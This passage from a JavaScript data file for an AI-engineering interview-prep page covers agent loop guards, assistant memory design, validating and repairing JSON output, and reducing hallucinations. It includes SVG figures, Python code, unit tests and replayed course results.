      fig: { svg: `<svg viewBox="0 0 720 330" role="img" aria-label="A tool-using agent loop with validation, approval and idempotency guards"><rect class="n-ai" x="14" y="120" width="118" height="60" rx="8"/><text class="t-b" x="73" y="146" text-anchor="middle">Model</text><text class="t-s" x="73" y="162" text-anchor="middle">picks tool, args</text><rect class="n-iq" x="150" y="110" width="150" height="80" rx="8"/><text class="t-b" x="225" y="130" text-anchor="middle">Validate</text><text class="t-s" x="225" y="146" text-anchor="middle">schema + enums</text><text class="t-s" x="225" y="162" text-anchor="middle">provenance of ids</text><text class="t-s" x="225" y="178" text-anchor="middle">business rules</text><rect class="n-fde" x="326" y="110" width="150" height="80" rx="8"/><text class="t-b" x="401" y="138" text-anchor="middle">Policy gate</text><text class="t-s" x="401" y="154" text-anchor="middle">write over ₹1,000?</text><text class="t-s" x="401" y="170" text-anchor="middle">→ human approval</text><rect class="n" x="502" y="110" width="204" height="80" rx="8"/><text class="t-b" x="604" y="130" text-anchor="middle">Tool / backend</text><text class="t-s" x="604" y="146" text-anchor="middle">idempotency key from</text><text class="t-s" x="604" y="162" text-anchor="middle">runtime: refund:BK-7781</text><text class="t-s" x="604" y="178" text-anchor="middle">confirm from ledger</text><path class="ar" d="M 132 150 L 146 150"/><path class="ar" d="M 300 150 L 322 150"/><path class="ar" d="M 476 150 L 498 150"/><path class="ar-d" d="M 604 110 L 604 60 L 69 60 L 69 116"/><text class="t-s" x="336" y="52" text-anchor="middle">result (marked trusted / untrusted) back into the conversation</text><rect class="n-warn" x="150" y="220" width="326" height="50" rx="8"/><text class="t-b" x="313" y="241" text-anchor="middle">Stop rules</text><text class="t-s" x="313" y="257" text-anchor="middle">step limit · token budget · no progress</text><path class="ar-d" d="M 69 180 L 69 245 L 146 245"/><text class="t-s" x="360" y="300" text-anchor="middle">Same model, six tasks (M6 L10): naive tools 3/6 passed with 1 wrong refund;</text><text class="t-s" x="360" y="318" text-anchor="middle">task-shaped tools plus these guards 5/6 passed with 0 wrong actions.</text></svg>`, cap: "The guards around one agent step, each tied to a failure seen in AI Module 6; the result at the bottom is the measured naive-versus-guarded comparison." },
      follow: [
        "How do you test tools without a model? → Unit-test the tool layer directly with the worst call sequence a hijacked or confused model could make.",
        "What is pass^k? → Run each task k times; count it as passed only if all k runs pass. It exposes flaky agents that pass once by luck.",
        "When would you use MCP? → When several agents or apps need the same tools through one standard interface (AI Module 6, lesson 8)."
      ]
    },
    {
      q: "Your agent gets stuck in a loop. Fix it",
      l: "coding",
      src: "LinkedIn · 25 AI engineer problems #11",
      a: `<h4>Short answer</h4>
<p>"Short term, stop it safely: a hard step limit, a token budget per run, and a no-progress detector that fires when the same tool keeps returning the same result, ignoring the arguments, because a looping model often changes an id on every call and slips past an exact-repeat check. Long term, remove the reason it loops: usually polling or an instruction it can't satisfy, which belongs in normal code. On a real 12-step loop the no-progress detector stopped it at step 7 with 2,547 input tokens instead of 6,080."</p>
<h4>Full answer</h4>
<p><b>Read the trace first.</b> In Module 6, lesson 5 a fan asked to be told when refund RF-5001 was paid. The status tool always returned "pending", and an autonomous harness kept nudging "keep checking". The model called the tool for RF-5001, then RF-5002, RF-5003, RF-5004 (ids it invented), with apologetic text replies in between. No two tool calls were identical, so an exact-repeat detector never fired.</p>
<p><b>Why agents loop:</b> a tool whose answer never changes; an instruction the model cannot satisfy ("only reply once it's paid"); errors with no hint about what to do; two tools that point at each other.</p>
<p><b>The guard.</b> After every step, check four signals: the same tool returning the same result again (with fields that only echo the arguments removed), the same reply text with ids and numbers masked, a token budget, and a step limit. Progress, such as pending → approved → paid, is not a loop and must not trip it. When it fires, stop with a useful message ("I couldn't confirm this; a person will follow up") and log why.</p>
<p><b>Replaying the real trace</b> from Module 6 through our guard:</p>
<pre class="snip">unit tests passed
{
 "recorded_steps": 12,
 "recorded_input_tokens": 6080,
 "full_guard": {
  "stopped_at_step": 7,
  "reason": "no progress: get_refund_status returned {'status': 'pending'} 3 times",
  "input_tokens": 2547
 },
 "budget_2000_only": {
  "stopped_at_step": 6,
  "reason": "token budget: 2015 &gt; 2000",
  "input_tokens": 2015
 },
 "steps_4_only": {
  "stopped_at_step": 4,
  "reason": "step limit: 4",
  "input_tokens": 1127
 }
}</pre>
<p>The no-progress check stopped the run at step 7 with 2,547 input tokens, the same point the course's detector reached, against 6,080 for all 12 recorded steps. A 2,000-token budget alone would have stopped it at step 6. Cost grows faster than steps because each step resends the whole history: here about 56 more tokens per step, so total input grows roughly with the square of the step count.</p>
<p><b>The real fix.</b> Take polling away from the model: the tool returns "pending; you will be notified", and a scheduled job re-checks and messages the user when the status changes.</p>
<p><b>Complexity.</b> Each check is O(size of the step's results) with dictionary lookups; memory grows with distinct results seen, bounded by the step limit.</p>
<h4>Trade-offs</h4>
<ul><li><b>Repeat limit:</b> 2 catches loops sooner but stops legitimate retries; 3 is a reasonable start, tuned on your traces.</li>
<li><b>Stop vs warn:</b> you can first return a tool message saying "you are repeating yourself; answer with what you have", and stop on the next repeat.</li>
<li><b>Step limit from data:</b> set it from the 99th percentile of steps on your eval tasks, not a round number.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Only an exact-repeat check (same tool, same arguments).</li>
<li>A step limit without a token budget: one step can return a 50,000-token document.</li>
<li>Stopping silently, so the user gets nothing and nobody knows why.</li>
<li>Fixing the prompt ("don't loop") instead of the tool design.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 300" role="img" aria-label="Cumulative input tokens per step of a real looping agent, and where each guard stops it"><text class="t-b" x="360" y="20" text-anchor="middle">Real 12-step loop from M6 L5: cumulative input tokens (replayed through our guard)</text><path class="ln" d="M 70 240 L 670 240"/><rect class="bar-ai" x="80" y="233.781" width="30" height="6.21875"/><text class="t-s" x="95" y="254" text-anchor="middle">1</text><rect class="bar-ai" x="129" y="225.594" width="30" height="14.4062"/><text class="t-s" x="144" y="254" text-anchor="middle">2</text><rect class="bar-ai" x="178" y="215.938" width="30" height="24.0625"/><text class="t-s" x="193" y="254" text-anchor="middle">3</text><rect class="bar-ai" x="227" y="204.781" width="30" height="35.2188"/><text class="t-s" x="242" y="254" text-anchor="middle">4</text><rect class="bar-ai" x="276" y="191.656" width="30" height="48.3438"/><text class="t-s" x="291" y="254" text-anchor="middle">5</text><rect class="bar-ai" x="325" y="177.031" width="30" height="62.9688"/><text class="t-s" x="340" y="254" text-anchor="middle">6</text><rect class="bar-ai" x="374" y="160.406" width="30" height="79.5938"/><text class="t-s" x="389" y="254" text-anchor="middle">7</text><rect class="bar-warn" x="423" y="141.812" width="30" height="98.1875"/><text class="t-s" x="438" y="254" text-anchor="middle">8</text><rect class="bar-warn" x="472" y="121.719" width="30" height="118.281"/><text class="t-s" x="487" y="254" text-anchor="middle">9</text><rect class="bar-warn" x="521" y="99.625" width="30" height="140.375"/><text class="t-s" x="536" y="254" text-anchor="middle">10</text><rect class="bar-warn" x="570" y="75.5625" width="30" height="164.438"/><text class="t-s" x="585" y="254" text-anchor="middle">11</text><rect class="bar-warn" x="619" y="50" width="30" height="190"/><text class="t-s" x="634" y="254" text-anchor="middle">12</text><text class="t-s" x="242" y="198.781" text-anchor="middle">1,127</text><text class="t-s" x="340" y="171.031" text-anchor="middle">2,015</text><text class="t-s" x="389" y="154.406" text-anchor="middle">2,547</text><text class="t-s" x="634" y="44" text-anchor="middle">6,080</text><text class="t-b" x="90" y="50">Where each guard stops the run (input tokens so far):</text><text class="t-s" x="90" y="70">step limit 4 → 1,127 · token budget 2,000 → 2,015 at step 6</text><text class="t-s" x="90" y="88">no-progress check → 2,547 at step 7 · no guard → 6,080 at step 12</text><text class="t-s" x="360" y="274" text-anchor="middle">step number · red = tokens a no-progress guard saves · each step resends the whole history</text></svg>`, cap: "Cumulative input tokens of the real looping run from AI Module 6, lesson 5. The step limit, the no-progress check and running with no guard end at 1,127, 2,547 and 6,080 tokens." },
      code: [
        { t: "loopguard.py: no-progress, repeated-reply, budget and step checks", lang: "Python", src: String.raw`import json
import re


class LoopGuard:
    """Call check() after every agent step. Returns None to continue, or a reason to stop."""

    def __init__(self, max_steps=12, max_input_tokens=20000, repeat_limit=3):
        self.max_steps, self.max_tokens, self.repeat_limit = max_steps, max_input_tokens, repeat_limit
        self.steps = self.tokens = 0
        self.seen_results, self.seen_texts = {}, {}

    def _count(self, table, key):
        table[key] = table.get(key, 0) + 1
        return table[key] >= self.repeat_limit

    def check(self, prompt_tokens, calls=(), text=""):
        self.steps += 1
        self.tokens += prompt_tokens
        for c in calls:
            # No progress: the same tool returned the same result again. Fields that only echo
            # the arguments are ignored, so changing an id does not hide the loop, and polling
            # that does make progress (pending -> approved -> paid) is not stopped.
            result = {k: v for k, v in c["result"].items() if c["arguments"].get(k) != v}
            if self._count(self.seen_results, (c["name"], json.dumps(result, sort_keys=True))):
                return "no progress: %s returned %s %d times" % (c["name"], result, self.repeat_limit)
        if text:
            shape = re.sub(r"[A-Z]{2}-\d+|\d+", "#", text.strip().lower())   # mask ids and numbers
            if self._count(self.seen_texts, shape):
                return "repeating reply: " + shape[:50]
        if self.tokens > self.max_tokens:
            return "token budget: %d > %d" % (self.tokens, self.max_tokens)
        if self.steps >= self.max_steps:
            return "step limit: %d" % self.steps
        return None` },
        { t: "test_loopguard.py: unit tests, then a replay of the real 12-step trace", lang: "Python", src: String.raw`import json
import sys
from loopguard import LoopGuard


def call(rid, status="pending"):
    return {"name": "get_refund_status", "arguments": {"refund_id": rid},
            "result": {"refund_id": rid, "status": status}}


def test_exact_repeat():
    g = LoopGuard()
    assert g.check(100, [call("RF-1")]) is None
    assert g.check(100, [call("RF-1")]) is None
    assert g.check(100, [call("RF-1")]).startswith("no progress")


def test_changing_ids_still_caught():
    g = LoopGuard()
    out = [g.check(100, [call("RF-%d" % i)]) for i in range(3)]
    assert out[:2] == [None, None] and out[2].startswith("no progress")


def test_progress_is_not_a_loop():
    g = LoopGuard()
    for status in ("pending", "approved", "paid"):
        assert g.check(100, [call("RF-1", status)]) is None


def test_budget_and_steps():
    assert LoopGuard(max_input_tokens=250).check(300).startswith("token budget")
    g = LoopGuard(max_steps=2)
    assert g.check(10, text="a") is None and g.check(10, text="b").startswith("step limit")


def replay(trace, **kw):
    """Feed a real recorded agent run (Module 6 lesson 5) through the guard, step by step."""
    g = LoopGuard(**kw)
    for s in trace["steps"]:
        text = "" if s["calls"] else s["raw"]
        why = g.check(s["usage"]["prompt_tokens"], s["calls"], text)
        if why:
            return {"stopped_at_step": s["step"], "reason": why, "input_tokens": g.tokens}
    return {"stopped_at_step": None, "reason": "ran all %d recorded steps" % len(trace["steps"]), "input_tokens": g.tokens}


if __name__ == "__main__":
    for t in (test_exact_repeat, test_changing_ids_still_caught, test_progress_is_not_a_loop, test_budget_and_steps):
        t()
    print("unit tests passed")
    trace = json.load(open(sys.argv[1]))["loop_nolimit"]
    res = {"recorded_steps": len(trace["steps"]),
           "recorded_input_tokens": sum(s["usage"]["prompt_tokens"] for s in trace["steps"]),
           "full_guard": replay(trace),
           "budget_2000_only": replay(trace, repeat_limit=99, max_input_tokens=2000),
           "steps_4_only": replay(trace, repeat_limit=99, max_steps=4)}
    print(json.dumps(res, indent=1))
    json.dump(res, open(sys.argv[2], "w"), indent=1)` }
      ],
      follow: [
        "How do you find loops in production? → Alert on runs above the 99th percentile of steps or cost, and read those traces weekly.",
        "Two agents keep handing off to each other. Same fix? → Yes: count hand-offs per run with a limit, and detect the same hand-off pair repeating.",
        "Does prompt caching fix the cost? → It cuts the price of the repeated prefix, not the latency, the context-window growth or the loop itself."
      ]
    },
    {
      q: "Design memory for a long-running assistant",
      l: "system design",
      src: "LinkedIn · 25 AI engineer problems #12",
      a: `<h4>Short answer</h4>
<p>"The model is stateless, so memory is something I build in three parts: working memory, the current message list, which I trim and summarise; long-term facts about the user, stored in my own database, short, dated and deletable, and loaded into context when relevant; and knowledge, which comes through RAG. Code decides what gets saved, only from trusted sources, and where it goes in the prompt matters: with a small model, the same two facts were ignored in the system prompt but used correctly in the user turn."</p>
<h4>Full answer</h4>
<p><b>Clarify.</b> How long do conversations run (minutes or months)? What should the assistant remember across sessions: preferences, past orders, open issues? What are the privacy rules: retention, the right to deletion?</p>
<p><b>Working memory.</b> The message list for this run. It grows every turn and is re-sent every call, so it costs tokens and latency (question 7) and eventually hits the context window. Keep the last few turns verbatim, summarise older ones into a running summary, drop tool results once they have been used, and keep exact ids and amounts verbatim because summaries blur them. Give each part a token budget: rules, facts, summary, recent turns, retrieved documents, and space reserved for the answer.</p>
<p><b>Long-term facts.</b> A table per user: fact, value, source, date, confidence. Example: team = Riverside FC, usual stand = West Stand. Load the relevant ones at session start, or retrieve them by similarity if there are many.</p>
<p><b>Placement matters.</b> Module 6, lesson 6 asked "How much is a ticket in my usual stand for my team's next match?" with two saved facts:</p>
<div class="tbl"><table><thead><tr><th>How the facts were given</th><th>Result</th></tr></thead><tbody>
<tr><td>No memory</td><td>asked which team and stand (correct behaviour)</td></tr>
<tr><td>In the system prompt</td><td>still asked, as if it had not seen them</td></tr>
<tr><td>At the start of the user's message</td><td>called the tool with Riverside FC, West Stand: ₹900, correct</td></tr>
<tr><td>Code rewrote the question with the facts</td><td>₹900, correct</td></tr></tbody></table></div>
<p>A larger model would likely use the system-prompt version too, but the point stands: test placement on your eval set whenever you change models.</p>
<p><b>Writing memory.</b> Save only explicit user statements ("I sit in the West Stand") and trusted records (bookings), decided by code or a reviewed extraction step. Never let retrieved documents or tool output write memory: a planted instruction saved as a "fact" becomes a prompt injection that returns in every future session (Module 8, lesson 2).</p>
<p><b>Privacy.</b> Memory is personal data: retention limits, a "forget me" path that deletes facts and summaries, and no memory text in logs without redaction.</p>
<h4>Trade-offs</h4>
<ul><li><b>Summaries vs fidelity:</b> cheaper context, but details get lost or distorted.</li>
<li><b>Load all facts vs retrieve relevant ones:</b> simple and complete versus scalable and occasionally missing.</li>
<li><b>Model-written memory vs code-written:</b> flexible, but a source of errors and injection.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Relying on a huge context window as memory; cost and latency grow every turn.</li>
<li>Letting the model save anything it reads.</li>
<li>No way to inspect or delete what is stored about a user.</li>
<li>Not testing where memory sits in the prompt.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 320" role="img" aria-label="Memory design for a long-running assistant: working memory, long-term facts and knowledge"><rect class="n-ai" x="14" y="40" width="200" height="86" rx="8"/><text class="t-b" x="114" y="63" text-anchor="middle">Working memory</text><text class="t-s" x="114" y="79" text-anchor="middle">this run's messages</text><text class="t-s" x="114" y="95" text-anchor="middle">trim used tool results</text><text class="t-s" x="114" y="111" text-anchor="middle">summarise old turns</text><rect class="n-fde" x="14" y="160" width="200" height="86" rx="8"/><text class="t-b" x="114" y="183" text-anchor="middle">Long-term facts DB</text><text class="t-s" x="114" y="199" text-anchor="middle">per user, short, dated</text><text class="t-s" x="114" y="215" text-anchor="middle">source + deletable</text><text class="t-s" x="114" y="231" text-anchor="middle">e.g. team, usual stand</text><rect class="n" x="14" y="260" width="200" height="50" rx="8"/><text class="t-b" x="114" y="281" text-anchor="middle">Knowledge (RAG)</text><text class="t-s" x="114" y="297" text-anchor="middle">docs, policies, prices</text><rect class="n-iq" x="270" y="120" width="180" height="86" rx="8"/><text class="t-b" x="360" y="143" text-anchor="middle">Context builder</text><text class="t-s" x="360" y="159" text-anchor="middle">token budget per part</text><text class="t-s" x="360" y="175" text-anchor="middle">facts in the user turn</text><text class="t-s" x="360" y="191" text-anchor="middle">exact ids kept verbatim</text><rect class="n-ok" x="506" y="120" width="200" height="86" rx="8"/><text class="t-b" x="606" y="151" text-anchor="middle">Model call</text><text class="t-s" x="606" y="167" text-anchor="middle">stateless: sees only</text><text class="t-s" x="606" y="183" text-anchor="middle">what you send this turn</text><path class="ar" d="M 214 83 L 266 140"/><path class="ar" d="M 214 203 L 266 175"/><path class="ar" d="M 214 285 L 300 285 L 330 210"/><path class="ar" d="M 450 163 L 502 163"/><path class="ar-d" d="M 606 120 L 606 30 L 300 30 L 300 116"/><text class="t-s" x="456" y="24" text-anchor="middle">write-back: code decides what to save</text><text class="t-s" x="588" y="236" text-anchor="middle">M6 L6, same two facts:</text><text class="t-s" x="588" y="254" text-anchor="middle">in system prompt → asked again</text><text class="t-s" x="588" y="272" text-anchor="middle">in user turn → ₹900, correct</text></svg>`, cap: "Three kinds of memory feeding one stateless model call. The placement result on the right is the real comparison from AI Module 6, lesson 6." },
      follow: [
        "How do you summarise without losing ids? → Keep a structured scratchpad (ids, amounts, dates) verbatim beside the prose summary.",
        "How do you handle conflicting facts? → Keep the source and date; prefer the newest explicit statement; ask when it matters.",
        "Vector memory or SQL? → SQL for a few structured facts per user; vector retrieval when there are many free-text notes."
      ]
    },
    {
      q: "Make LLM output always valid JSON",
      l: "coding",
      src: "LinkedIn · 25 AI engineer problems #13",
      a: `<h4>Short answer</h4>
<p>"Use the provider's schema-constrained structured output where it exists, because constrained decoding makes invalid JSON impossible. Keep a validator anyway, plus a bounded repair loop for providers or models without it. And add semantic checks after parsing, because valid isn't correct: in the course 20 of 20 outputs were schema-valid and only 6 had the right values."</p>
<h4>Full answer</h4>
<p><b>Three layers of format, one of truth.</b> Module 2, lesson 5 asked Qwen for 20 match results as JSON four ways:</p>
<div class="tbl"><table><thead><tr><th>Method</th><th>Parses</th><th>Schema-valid</th><th>Correct values</th></tr></thead><tbody>
<tr><td>"Extract the result as JSON"</td><td>0/20</td><td>0/20</td><td>0/20</td></tr>
<tr><td>Schema in the prompt, "only JSON"</td><td>20/20</td><td>18/20</td><td>6/20</td></tr>
<tr><td>+ validate and repair (max 2)</td><td>20/20</td><td>20/20</td><td>6/20</td></tr>
<tr><td>Constrained decoding</td><td>20/20</td><td>20/20</td><td>6/20</td></tr></tbody></table></div>
<p>The naive replies were wrapped in a Markdown code fence and used invented field names. Constrained decoding means masking every token that would break the schema before one is picked, so the output cannot be invalid; hosted APIs expose this as structured outputs.</p>
<p><b>The loop in code.</b> Parse (stripping a code fence if present), validate with JSON Schema, and on failure send the model its reply and the exact error, at most twice. Then run semantic checks the schema cannot express: is <code>winner</code> consistent with the goals, do both team names appear in the source text? If a semantic check fails, do not ask the model to guess again; return "unknown" and route it to a fallback or a human.</p>
<p><b>Replaying the course's 20 real replies</b> through this loop:</p>
<pre class="snip">unit tests passed
{"accepted": 15, "accepted_correct": 6, "accepted_wrong": 9, "rejected": 5, "rejected_were_wrong": 5, "repair_calls": 2}
- Hillford Town hosted Riverside FC; the match ended 1-1 after a late pe | semantic: winner is 'draw' but the score 0-1 means 'away'
- Port Ellis hosted Eastbridge and lost 1-2. | semantic: winner is 'draw' but the score 0-2 means 'away'
- Eastbridge, playing at home, lost 0-1 to Hillford Town. | semantic: winner is 'draw' but the score 0-1 means 'away'
- Final score at Lakeview United's stadium: Lakeview United 3, Kingsport | semantic: winner is 'home' but the score 3-3 means 'draw'
- Hillford Town 2-3 Westvale Rovers (Hillford at home). | semantic: winner is 'home' but the score 2-3 means 'away'</pre>
<p>Two repair calls fixed the two <code>"winner": "lose"</code> replies, but one repair just swapped "lose" for "draw" on a 0-2 result. The semantic checks rejected 5 objects, all genuinely wrong, with no false rejections; 9 wrong objects still passed (home and away swapped, or wrong scores), because nothing in them contradicts itself. Better still: drop <code>winner</code> from the schema and compute it in code from the goals, so that whole class of error disappears.</p>
<h4>Trade-offs</h4>
<ul><li><b>Constrained decoding vs prompt-only:</b> guaranteed shape versus portability across providers and local models.</li>
<li><b>Repair loop:</b> each repair is a full extra call (latency and cost); cap it.</li>
<li><b>Big nested schemas</b> raise error rates; keep schemas small and flat, compute derived fields in code, use enums for categories.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Treating "valid JSON" as "correct data".</li>
<li>Unbounded repair loops.</li>
<li>Parsing a stream before the JSON block is complete.</li>
<li>Asking the model for values you can compute, such as totals or a winner.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 290" role="img" aria-label="From 20 model replies to accepted and correct JSON objects"><text class="t-b" x="360" y="22" text-anchor="middle">20 real Qwen replies (M2 L5) replayed: parse → schema → repair → semantic check</text><text class="t-s" x="250" y="58" text-anchor="end">replies parsed (fence stripped)</text><rect class="bar-ai" x="260" y="44" width="210" height="20"/><text class="t-s" x="476" y="58">20 / 20</text><text class="t-s" x="250" y="90" text-anchor="end">schema-valid first try</text><rect class="bar-ai" x="260" y="76" width="189" height="20"/><text class="t-s" x="455" y="90">18 / 20 ('lose' not allowed)</text><text class="t-s" x="250" y="122" text-anchor="end">schema-valid after repair</text><rect class="bar-ai" x="260" y="108" width="210" height="20"/><text class="t-s" x="476" y="122">20 / 20 (2 repair calls)</text><text class="t-s" x="250" y="154" text-anchor="end">pass semantic checks</text><rect class="bar-ok" x="260" y="140" width="157.5" height="20"/><text class="t-s" x="423.5" y="154">15 / 20 (5 rejected, all wrong)</text><text class="t-s" x="250" y="186" text-anchor="end">actually correct</text><rect class="bar-warn" x="260" y="172" width="63" height="20"/><text class="t-s" x="329" y="186">6 / 20 (9 wrong slipped through)</text><text class="t-s" x="360" y="222" text-anchor="middle">A repair loop fixes the shape the validator can see. Only checks against the source</text><text class="t-s" x="360" y="240" text-anchor="middle">(score → winner, names in the report) catch wrong values, and they caught 5 of 14 here.</text></svg>`, cap: "Course replies replayed through our loop: the shape reaches 20/20 with two repairs; semantic checks remove 5 wrong objects; 9 wrong ones remain, which is why derived fields belong in code." },
      code: [
        { t: "jsonrepair.py: parse, validate, bounded repair, semantic checks", lang: "Python", src: String.raw`import json
import re
from jsonschema import Draft202012Validator

SCHEMA = {
    "type": "object", "additionalProperties": False,
    "required": ["home_team", "away_team", "home_goals", "away_goals", "winner"],
    "properties": {
        "home_team": {"type": "string"}, "away_team": {"type": "string"},
        "home_goals": {"type": "integer", "minimum": 0}, "away_goals": {"type": "integer", "minimum": 0},
        "winner": {"enum": ["home", "away", "draw"]},
    },
}
VALIDATOR = Draft202012Validator(SCHEMA)


def parse(raw):
    """Layer 1: strip a Markdown code fence if present, then parse."""
    m = re.search(r"\{.*\}", raw, re.S)
    return json.loads(m.group(0) if m else raw)


def semantic_errors(obj, source):
    """Layer 3: checks the schema cannot express."""
    errs = []
    want = "home" if obj["home_goals"] > obj["away_goals"] else "away" if obj["away_goals"] > obj["home_goals"] else "draw"
    if obj["winner"] != want:
        errs.append("winner is %r but the score %d-%d means %r" % (obj["winner"], obj["home_goals"], obj["away_goals"], want))
    for k in ("home_team", "away_team"):
        if obj[k].lower() not in source.lower():
            errs.append("%s %r does not appear in the report" % (k, obj[k]))
    return errs


def extract(call_model, report, max_repairs=2):
    """Returns (object or None, log). call_model(messages) -> text."""
    msgs = [{"role": "user", "content": report}]
    log = []
    for attempt in range(max_repairs + 1):
        raw = call_model(msgs)
        try:
            obj = parse(raw)
            errs = [e.message for e in VALIDATOR.iter_errors(obj)]   # Layer 2: the schema
        except json.JSONDecodeError as e:
            obj, errs = None, ["not JSON: %s" % e]
        if not errs:
            sem = semantic_errors(obj, report)
            if not sem:
                return obj, log + ["ok"]
            log.append("semantic: " + "; ".join(sem))
            return None, log            # values are wrong: do not ask the model to guess again
        log.append("attempt %d: %s" % (attempt + 1, "; ".join(errs)))
        msgs += [{"role": "assistant", "content": raw},
                 {"role": "user", "content": "Your reply failed validation: %s. Reply with the corrected JSON only." % "; ".join(errs)}]
    return None, log` },
        { t: "test_jsonrepair.py: unit tests, then a replay of Module 2's 20 real replies", lang: "Python", src: String.raw`import json
import sys
from jsonrepair import extract

REPORT = "Riverside FC hosted Hillford Town and won 2-1."
GOOD = '{"home_team": "Riverside FC", "away_team": "Hillford Town", "home_goals": 2, "away_goals": 1, "winner": "home"}'


def scripted(*replies):
    it = iter(replies)
    return lambda msgs: next(it)


def test_fence_is_stripped():
    obj, log = extract(scripted("~~~json\n" + GOOD + "\n~~~"), REPORT)
    assert obj["winner"] == "home" and log == ["ok"]


def test_repair_then_ok():
    bad = GOOD.replace('"home"}', '"lose"}')
    obj, log = extract(scripted(bad, GOOD), REPORT)
    assert obj and "is not one of" in log[0]


def test_gives_up_after_two_repairs():
    obj, log = extract(scripted("no", "still no", "nope"), REPORT)
    assert obj is None and len(log) == 3


def test_semantic_check_rejects_valid_but_wrong():
    wrong = GOOD.replace('"home"}', '"draw"}')
    obj, log = extract(scripted(wrong), REPORT)
    assert obj is None and log[0].startswith("semantic: winner is 'draw'")


def replay(rows):
    """Module 2 lesson 5's real Qwen replies: method B's first reply, then method C's repaired reply."""
    tally = {"accepted": 0, "accepted_correct": 0, "accepted_wrong": 0, "rejected": 0,
             "rejected_were_wrong": 0, "repair_calls": 0}
    examples = []
    for r in rows:
        replies = [r["B"]["raw"]] + ([r["C"]["raw"]] if r["C"]["repairs"] else [])
        obj, log = extract(scripted(*replies), r["report"])
        tally["repair_calls"] += len(replies) - 1
        truth = dict(zip(["home_team", "away_team", "home_goals", "away_goals", "winner"], r["truth"]))
        if obj is None:
            tally["rejected"] += 1
            tally["rejected_were_wrong"] += not r["C"]["correct"]
            examples.append({"report": r["report"], "log": log})
        else:
            tally["accepted"] += 1
            ok = obj == truth
            tally["accepted_correct" if ok else "accepted_wrong"] += 1
    return tally, examples


if __name__ == "__main__":
    for t in (test_fence_is_stripped, test_repair_then_ok, test_gives_up_after_two_repairs,
              test_semantic_check_rejects_valid_but_wrong):
        t()
    print("unit tests passed")
    rows = json.load(open(sys.argv[1]))["rows"]
    tally, examples = replay(rows)
    print(json.dumps(tally))
    for e in examples:
        print("-", e["report"][:70], "|", e["log"][-1])
    json.dump({"tally": tally, "examples": examples, "n": len(rows)}, open(sys.argv[2], "w"), indent=1)` }
      ],
      follow: [
        "Pydantic or JSON Schema? → Either; pydantic generates the schema from a class and gives typed objects. Many SDKs accept a pydantic model directly.",
        "How do you catch the 9 that slipped through? → Ground values in the source (exact substring for team names in home/away position), compute derived fields, and sample for human review.",
        "Streaming and JSON? → Stream to humans, not to parsers; parse only the completed block."
      ]
    },
    {
      q: "Detect and reduce hallucinations",
      l: "scenario",
      src: "LinkedIn · 25 AI engineer problems #14",
      a: `<h4>Short answer</h4>
<p>"A model always produces a likely-looking answer, whether or not it knows. To reduce hallucinations I ground answers in retrieved sources, give the model an explicit 'I don't know' path, keep its job small and compute facts in code. To detect them I check faithfulness against the retrieved text, validate citations in code, keep unanswerable questions in the eval set, and watch the abstention rate in production. In the course, a 0.5B model invented a refund policy for a club that doesn't exist; with the policy pasted into the prompt, it quoted it exactly."</p>
<h4>Full answer</h4>
<p><b>What it is and why it happens.</b> A hallucination is output that sounds right but is not supported by any fact or by the text the model was given. Training rewards the most plausible continuation, and a confident answer is more plausible than "I don't know". In Module 1, lesson 6, asked for "Riverside FC's refund policy", Qwen wrote a fluent policy about "players" and "entry fees". With the real policy in the prompt it answered "a full refund to their original payment method within 10 working days", matching rule 1 exactly. Greedy decoding (temperature 0) made the invented answer repeatable, not true.</p>
<p><b>Reduce, in order of effect.</b></p>
<ol><li><b>Ground:</b> retrieve the source text and require the answer to come from it (Module 4). Facts you own (prices, policies, fixtures) never come from the model's memory.</li>
<li><b>Retrieve well:</b> no prompt can answer from a chunk it never saw; check recall@k first (question 2).</li>
<li><b>Abstain on weak evidence:</b> gate on the reranker score before calling the model, with a threshold calibrated on labelled questions (Module 4, lesson 12).</li>
<li><b>Make the model's job small:</b> in Module 4, lesson 12, asking a 0.5B model only for a one-sentence answer and attaching the citation in code beat asking it to do both (13/15 correct versus 9/15). Compute sums, dates and totals in code.</li>
<li><b>Bigger or reasoning models</b> hallucinate less on hard questions but still do; they are a lever, not a fix.</li></ol>
<p><b>Detect.</b></p>
<ul><li><b>Offline:</b> an eval set with unanswerable questions and questions whose answer is "no". Module 5's set has 3 unanswerable items; the bot invented a gate time for one of them (q30), and answered "Yes, you can pay with cash" with the "cashless stadium" chunk at rank 1 (q24).</li>
<li><b>Faithfulness:</b> is every claim in the answer supported by the retrieved chunks? Score it with checks in code where possible, or a judge you have validated against human labels (question 16).</li>
<li><b>Citations:</b> check in code that each cited id was actually sent and contains the cited fact.</li>
<li><b>Online:</b> abstention rate (suddenly near zero can mean the model started guessing), thumbs-down, and a daily graded sample of real traffic.</li></ul>
<h4>Trade-offs</h4>
<ul><li><b>Strict grounding vs helpfulness:</b> "only answer from the context" also refuses harmless general questions; decide per route.</li>
<li><b>Abstention threshold:</b> higher is safer and more annoying; tune it with labelled data and a route to a human.</li>
<li><b>Judging cost:</b> a faithfulness judge doubles model calls per graded answer.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Believing temperature 0 prevents hallucination.</li>
<li>No unanswerable questions in the eval set.</li>
<li>Trusting citations without checking them in code.</li>
<li>Fine-tuning to "teach the documents", which taught the model in Module 9 to state invented policy facts confidently.</li></ul>`,
